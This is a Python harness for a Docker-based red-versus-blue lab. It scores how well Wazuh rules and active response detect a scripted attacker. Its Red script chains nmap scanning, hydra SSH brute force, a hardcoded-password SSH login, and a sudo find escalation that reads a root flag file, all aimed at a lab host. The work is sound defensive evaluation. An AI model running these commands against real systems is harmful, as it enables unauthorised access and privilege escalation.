"""Harness do laboratório real: sobe a rodada, executa o Red, coleta e julga.

Roda no host do Docker, nunca dentro de um contêiner de agente:

* cada rodada recria alvo e manager do zero (é o snapshot limpo);
* o Blue entra só com regras e resposta ativa, aplicadas no boot do manager;
* todo comando do Red passa por aqui, que registra o gabarito por fora: o Red não
  tem como falsificar o que fez nem quando fez;
* a flag é sorteada a cada rodada e a captura é constatada pela saída do comando.

    python -m darwin.lab fumaca --duracao 600
"""

from __future__ import annotations

import argparse
import json
import os
import random
import secrets
import subprocess
import sys
import threading
import time
from dataclasses import asdict, dataclass, field
from pathlib import Path

from .formatos import AcaoRed, Checagem, EventoBenigno, alerta_wazuh, escrever_jsonl, ler, ler_jsonl, para_dict
from .juiz import Placar, Regras, julgar
from .painel import Feed

RAIZ = Path(__file__).resolve().parent.parent
LAB = RAIZ / "lab"
FIXOS = {2, 5, 10}  # juiz, manager, alvo


@dataclass(frozen=True)
class ConfigBlue:
    """Tudo o que o Blue controla no Wazuh do laboratório."""

    regras_xml: str = ""  # corpo de um <group>: uma ou mais <rule>
    resposta_ativa: tuple[str, ...] = ()  # IDs de regra que disparam firewall-drop
    timeout_bloqueio_s: int = 300

    def escrever(self, pasta: Path) -> None:
        pasta.mkdir(parents=True, exist_ok=True)
        regras = pasta / "local_rules.xml"
        if self.regras_xml.strip():
            regras.write_text(f'<group name="darwin,">\n{self.regras_xml}\n</group>\n', encoding="utf-8")
        else:
            regras.unlink(missing_ok=True)
        ar = pasta / "ar.xml"
        if self.resposta_ativa:
            ar.write_text(
                "<ossec_config>\n  <active-response>\n    <command>firewall-drop</command>\n"
                "    <location>local</location>\n"
                f"    <rules_id>{','.join(self.resposta_ativa)}</rules_id>\n"
                f"    <timeout>{self.timeout_bloqueio_s}</timeout>\n"
                "  </active-response>\n</ossec_config>\n",
                encoding="utf-8",
            )
        else:
            ar.unlink(missing_ok=True)


@dataclass
class Rodada:
    numero: int
    pasta: Path
    ip_red: str
    ips_benignos: list[str]
    flag: str
    inicio: float = 0.0
    acoes: list[AcaoRed] = field(default_factory=list)


class Laboratorio:
    def __init__(
        self,
        base: Path,
        rng: random.Random,
        duracao_s: int = 900,
        intervalo_s: int = 20,
        red_runtime: str = "runsc",
        projeto: str = "darwin",
        feed: Feed | None = None,
    ) -> None:
        self.base = Path(base).resolve()  # o Compose lê caminho relativo sem ./ como nome de volume
        self.rng = rng
        self.duracao_s = duracao_s
        self.intervalo_s = intervalo_s
        self.red_runtime = red_runtime
        self.projeto = projeto
        self.feed = feed
        self._tail: subprocess.Popen | None = None

    # --- infraestrutura -------------------------------------------------

    def _env(self, rodada: Rodada | None) -> dict[str, str]:
        env = dict(os.environ)
        env.update(
            RED_RUNTIME=self.red_runtime,
            DURACAO=str(self.duracao_s),
            INTERVALO=str(self.intervalo_s),
            SEMENTE=str(rodada.numero if rodada else 0),
            RODADA_DIR=str(rodada.pasta if rodada else self.base / "vazia"),
            IP_RED=rodada.ip_red if rodada else "10.66.0.250",
        )
        ips = rodada.ips_benignos if rodada else ["10.66.0.251", "10.66.0.252", "10.66.0.253"]
        for i, ip in enumerate(ips, 1):
            env[f"IP_B{i}"] = ip
        return env

    def compose(self, *args: str, rodada: Rodada | None = None, timeout: int = 900) -> subprocess.CompletedProcess:
        cmd = ["docker", "compose", "-p", self.projeto, "-f", str(LAB / "compose.yml"), *args]
        r = subprocess.run(cmd, env=self._env(rodada), capture_output=True, text=True, timeout=timeout)
        if r.returncode != 0:
            raise RuntimeError(f"docker compose {' '.join(args)} falhou ({r.returncode}):\n{r.stderr[-3000:]}")
        return r

    def construir(self) -> None:
        subprocess.run(
            ["docker", "build", "-q", "-t", "darwin-benigno", "-f", str(LAB / "benigno" / "Dockerfile"), str(RAIZ)],
            check=True, timeout=1800,
        )
        self.compose("build", "-q", timeout=3600)

    def _exec(self, servico: str, comando: str, timeout: int = 60) -> subprocess.CompletedProcess:
        return subprocess.run(
            ["docker", "exec", f"{self.projeto}-{servico}-1", "sh", "-c", comando],
            capture_output=True, text=True, timeout=timeout,
        )

    def derrubar(self) -> None:
        self.compose("--profile", "trafego", "down", "-v", "--remove-orphans", "-t", "5")

    # --- rodada -----------------------------------------------------------

    def preparar(self, numero: int, blue: ConfigBlue, nome_red: str = "red", nome_blue: str = "blue") -> Rodada:
        hosts = self.rng.sample([h for h in range(20, 250) if h not in FIXOS], 4)
        rodada = Rodada(
            numero=numero,
            pasta=self.base / f"rodada_{numero:02d}",
            ip_red=f"10.66.0.{hosts[0]}",
            ips_benignos=[f"10.66.0.{h}" for h in hosts[1:]],
            flag="DARWIN{" + secrets.token_hex(12) + "}",
        )
        (rodada.pasta / "saida").mkdir(parents=True, exist_ok=True)
        blue.escrever(rodada.pasta / "blue")
        self._timeout_bloqueio = blue.timeout_bloqueio_s
        (rodada.pasta / "blue.json").write_text(json.dumps(asdict(blue), indent=2), encoding="utf-8")

        self.derrubar()
        self.compose("up", "-d", "--force-recreate", "manager", "alvo", "red", rodada=rodada)
        self._esperar_pronto()
        self._exec("alvo", f"printf '%s\\n' '{rodada.flag}' > /root/flag.txt && chmod 600 /root/flag.txt")
        rodada.inicio = time.time()
        if self.feed:
            self.feed.emitir("inicio", rodada=numero, red=nome_red, blue=nome_blue, duracao_s=self.duracao_s,
                             defesa={"regras": ["fábrica"] + (["local"] if blue.regras_xml.strip() else []),
                                     "bloqueia": list(blue.resposta_ativa)},
                             benignos=rodada.ips_benignos)
            self._acompanhar_alertas(rodada)
        self.compose("--profile", "trafego", "up", "-d", "benigno1", "benigno2", "benigno3", "juiz", rodada=rodada)
        return rodada

    def _acompanhar_alertas(self, rodada: Rodada, nivel_minimo: int = 5) -> None:
        """Repassa ao painel cada alerta no instante em que o manager o grava."""
        self._tail = subprocess.Popen(
            ["docker", "exec", f"{self.projeto}-manager-1", "tail", "-n", "0", "-F", "/var/ossec/logs/alerts/alerts.json"],
            stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True,
        )
        bons = set(rodada.ips_benignos)

        def ler(proc: subprocess.Popen) -> None:
            for linha in proc.stdout:
                try:
                    bruto = json.loads(linha)
                    alerta = alerta_wazuh(bruto)
                except (ValueError, KeyError):
                    continue
                if alerta.regra in ("651", "652"):  # firewall-drop bloqueou (ou liberou) um IP
                    dados = bruto.get("data") or {}
                    ip = dados.get("srcip") or (((dados.get("parameters") or {}).get("alert") or {}).get("data") or {}).get("srcip")
                    if alerta.regra == "651" and ip:
                        papel = "red" if ip == rodada.ip_red else "benigno" if ip in bons else "outro"
                        self.feed.emitir("bloqueio", rodada=rodada.numero, t=alerta.ts - rodada.inicio, papel=papel,
                                         origem=ip, duracao_s=self._timeout_bloqueio)
                    continue
                if alerta.nivel < nivel_minimo:
                    continue
                papel = "red" if alerta.origem == rodada.ip_red else "benigno" if alerta.origem in bons else "outro"
                descricao = ""
                try:
                    descricao = json.loads(linha).get("rule", {}).get("description", "")
                except ValueError:
                    pass
                self.feed.emitir("alerta", rodada=rodada.numero, t=alerta.ts - rodada.inicio, regra=alerta.regra,
                                 nivel=alerta.nivel, papel=papel, descricao=descricao, origem=alerta.origem,
                                 tecnicas=list(alerta.tecnicas))

        threading.Thread(target=ler, args=(self._tail,), daemon=True).start()

    def _parar_alertas(self) -> None:
        if self._tail:
            self._tail.terminate()
            self._tail = None

    def _esperar_pronto(self, limite_s: int = 420) -> None:
        fim = time.time() + limite_s
        while time.time() < fim:
            agentes = self._exec("manager", "/var/ossec/bin/agent_control -l 2>/dev/null").stdout
            web = self._exec("red", "curl -s -m 3 http://10.66.0.10:8080/api/status").stdout
            if "alvo" in agentes and "Active" in agentes.split("alvo", 1)[1].split("\n", 1)[0] and '"ok"' in web:
                time.sleep(20)  # deixa o logcollector abrir os arquivos
                return
            time.sleep(5)
        raise TimeoutError("laboratório não ficou pronto: agente do alvo ou loja fora do ar")

    def red(self, rodada: Rodada, comando: str, tecnica: str, fase: str, timeout: int = 240) -> tuple[int, str]:
        """Executa um comando do Red e registra o gabarito por fora do contêiner dele."""
        ts = time.time()
        try:
            r = self._exec("red", comando, timeout=timeout)
            rc, saida = r.returncode, r.stdout + r.stderr
        except subprocess.TimeoutExpired as erro:
            parcial = erro.stdout or ""
            rc, saida = 124, parcial.decode(errors="replace") if isinstance(parcial, bytes) else parcial
        acao = AcaoRed(
            ts=ts, id=f"r{len(rodada.acoes) + 1:02d}", tecnica=tecnica, fase=fase, origem=rodada.ip_red,
            sucesso=rc == 0, objetivo=rodada.flag in saida,
        )
        rodada.acoes.append(acao)
        escrever_jsonl(rodada.pasta / "gabarito.jsonl", [acao], anexar=True)
        if self.feed:
            self.feed.emitir("acao", rodada=rodada.numero, t=ts - rodada.inicio, id=acao.id, tecnica=tecnica,
                             fase=fase, sucesso=acao.sucesso, objetivo=acao.objetivo)
        registro = {**para_dict(acao), "comando": comando, "rc": rc, "duracao_s": round(time.time() - ts, 1),
                    "saida": saida[-4000:]}
        with open(rodada.pasta / "comandos.jsonl", "a", encoding="utf-8") as arq:
            arq.write(json.dumps(registro, ensure_ascii=False) + "\n")
        return rc, saida

    def encerrar(self, rodada: Rodada, cauda_s: int = 60) -> Placar:
        """Espera o tráfego benigno terminar, recolhe os alertas e julga."""
        restante = rodada.inicio + self.duracao_s + 15 - time.time()
        if restante > 0:
            time.sleep(restante)
        time.sleep(cauda_s)
        for _ in range(60):  # os benignos gravam o JSONL ao sair
            vivos = subprocess.run(
                ["docker", "ps", "-q", *[a for n in ("benigno1", "benigno2", "benigno3", "juiz")
                                          for a in ("-f", f"name={self.projeto}-{n}-1")]],
                capture_output=True, text=True,
            ).stdout.split()
            if not vivos:
                break
            time.sleep(5)
        self._parar_alertas()
        alertas_arq = rodada.pasta / "alerts.json"
        subprocess.run(
            ["docker", "cp", f"{self.projeto}-manager-1:/var/ossec/logs/alerts/alerts.json", str(alertas_arq)],
            check=True, capture_output=True,
        )
        saida = rodada.pasta / "saida"
        benignos = [e for arq in saida.glob("benigno_*.jsonl") for e in ler(arq, EventoBenigno)]
        checagens = ler(saida / "checagens.jsonl", Checagem) if (saida / "checagens.jsonl").exists() else []
        placar = julgar(
            rodada.acoes,
            [alerta_wazuh(d) for d in ler_jsonl(alertas_arq)],
            benignos,
            checagens,
            Regras(ips_red=frozenset({rodada.ip_red}), ips_benignos=frozenset(rodada.ips_benignos)),
        )
        (rodada.pasta / "placar.json").write_text(json.dumps(asdict(placar), ensure_ascii=False, indent=2), encoding="utf-8")
        if self.feed:
            self.feed.emitir("placar", rodada=rodada.numero, **asdict(placar))
        return placar


# --- Red roteirizado para a rodada de fumaça ---------------------------------

ALVO = "10.66.0.10"
SSH = f"sshpass -p suporte123 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 -o LogLevel=ERROR suporte@{ALVO}"

ROTEIRO: list[tuple[str, str, str]] = [
    ("T1046", "recon", f"nmap -sT -Pn -n -p 22,80,443,8080 {ALVO}"),
    ("T1595", "recon", "for p in admin login .git .env backup wp-admin phpmyadmin api/v1 console config; do "
                       f"curl -s -o /dev/null -w '%{{http_code}} /'$p'\\n' http://{ALVO}:8080/$p; done"),
    ("T1110", "acesso_inicial", f"hydra -L /listas/usuarios.txt -P /listas/senhas.txt -t 4 -f -I ssh://{ALVO}"),
    ("T1059", "execucao", f"{SSH} 'id; uname -a'"),
    ("T1548", "escalada", f"{SSH} 'sudo -n find /root -maxdepth 0 -exec id \\;'"),
    ("T1005", "objetivo", f"{SSH} 'sudo -n find /root/flag.txt -exec cat {{}} \\;'"),
]

BLUES = {
    "padrao": ConfigBlue(),  # só as regras de fábrica do Wazuh, sem resposta ativa
    "bloqueio": ConfigBlue(resposta_ativa=("5712", "5763"), timeout_bloqueio_s=300),  # força bruta no SSH
}


def fumaca(args: argparse.Namespace) -> None:
    feed = Feed(Path(args.saida) / "painel.jsonl")
    feed.reiniciar(modo="laboratorio", semente=args.semente, rodadas=len(args.blues))
    lab = Laboratorio(Path(args.saida), random.Random(args.semente), duracao_s=args.duracao,
                      red_runtime=args.red_runtime, feed=feed)
    if not args.sem_build:
        print("construindo imagens...", flush=True)
        lab.construir()
    try:
        for numero, nome in enumerate(args.blues, 1):
            print(f"\n== rodada {numero}: Blue '{nome}'", flush=True)
            rodada = lab.preparar(numero, BLUES[nome], nome_red="red-roteirizado", nome_blue=f"blue-{nome}")
            print(f"   Red em {rodada.ip_red}, benignos em {', '.join(rodada.ips_benignos)}", flush=True)
            time.sleep(args.atraso_red)
            for tecnica, fase, comando in ROTEIRO:
                rc, saida = lab.red(rodada, comando, tecnica, fase)
                print(f"   {tecnica:<6} {fase:<15} rc={rc:<3} {saida.strip().splitlines()[-1][:90] if saida.strip() else ''}", flush=True)
            placar = lab.encerrar(rodada)
            print(f"   resultado: {placar.resultado} ({placar.motivo})")
            print(f"   detecção {placar.taxa_deteccao:.0%} de {placar.acoes_red}, MTTD {placar.mttd_s}, "
                  f"FP {placar.falsos_positivos}, SLA {placar.sla if placar.sla is None else f'{placar.sla:.1%}'}", flush=True)
    finally:
        lab._parar_alertas()
        if not args.manter:
            lab.derrubar()


def main(argv: list[str] | None = None) -> None:
    if hasattr(sys.stdout, "reconfigure"):
        sys.stdout.reconfigure(encoding="utf-8")
    ap = argparse.ArgumentParser(description="Laboratório real do Panthera Darwin.")
    sub = ap.add_subparsers(dest="modo", required=True)
    f = sub.add_parser("fumaca", help="rodadas com Red roteirizado, para validar o laboratório")
    f.add_argument("--blues", nargs="+", default=["padrao", "bloqueio"], choices=sorted(BLUES))
    f.add_argument("--duracao", type=int, default=600)
    f.add_argument("--atraso-red", type=int, default=60, help="segundos de tráfego só benigno antes do Red")
    f.add_argument("--semente", type=int, default=1)
    f.add_argument("--saida", default="execucoes/fumaca")
    f.add_argument("--red-runtime", default="runsc")
    f.add_argument("--sem-build", action="store_true")
    f.add_argument("--manter", action="store_true", help="não derruba o laboratório no fim")
    sub.add_parser("derrubar")
    args = ap.parse_args(argv)
    if args.modo == "fumaca":
        fumaca(args)
    else:
        Laboratorio(Path("execucoes"), random.Random()).derrubar()


if __name__ == "__main__":
    main()
